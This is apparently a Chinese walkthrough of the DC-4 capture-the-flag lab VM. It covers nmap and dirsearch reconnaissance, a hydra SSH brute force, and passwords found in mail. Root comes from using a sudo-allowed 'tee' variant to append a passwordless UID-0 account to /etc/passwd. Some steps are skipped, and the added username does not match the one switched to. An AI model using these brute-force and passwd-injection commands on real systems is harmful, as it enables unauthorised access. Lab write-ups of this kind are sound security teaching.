# DC-4

## 一.扫描IP和端口

1.扫描IP

```
nmap -sP 192.168.246.0/24
```

![image-20261126111917523](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261126111917523.png)

IP：192.168.246.172

### 2.端口

```
nmap -A -p- -v 192.168.246.172
```

![image-20261126112024451](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261126112024451.png)

22和80

![image-20261126112400587](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261126112400587.png)

nginx 1.15.10

### 3.目录扫描和指纹识别

```
dirsearch -u http://192.168.246.172
```

4.框架

whatweb http://192.168.246.172/   









通过查看数据库找到了之前的旧密码备份文件，使用备份文件爆破尝试：

```
hydra -l jim -P /home/kali/Desktop/1111.txt ssh://192.168.246.172 -t 4 -V
```

jim/jibril04

```
ssh jim@192.168.246.172 -p 22
```

发现还是没有权限，发现上面告诉jim有一封信，我们进行查看（一般mail会存放在var 目录下）。

```
cd /var/mail
cat jim
```

发现charles的密码（直接邮件发送，真是一个合格的员工），然后我们进入charles账户。

### 用户名：charles

### 密码：^xHhA&hvim0y

```
su charles
ls
id
whoami
sudo -l
```

![image-20261130104920993](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261130104920993.png)

发现teehee可以无密码root调用

总结一下，此命令就是可以将文件末行添加，发现此命令如果有权限的话，可以进行提权，

我们进行添加命令。

```
sudo teehee -a /etc/passwd
demo::0:0:::/bin/bash
```

![image-20261130104716021](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261130104716021.png)

```
su chengfeng
```

切换用户

![image-20261130104747284](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261130104747284.png)

发现拿到root权限

### 原理：

Linux 判断一个进程是不是 root，只看它的 UID 是否为 0，而不看账户名叫什么。

所以只要能在 /etc/passwd 里写进一行 UID=0 的账户，这个账户天生就拥有 root 权限。teehee 提供了"用 root 权限写文件"的能力，你用它写下了"UID=0"这行数据，两者结合就绕过了权限限制。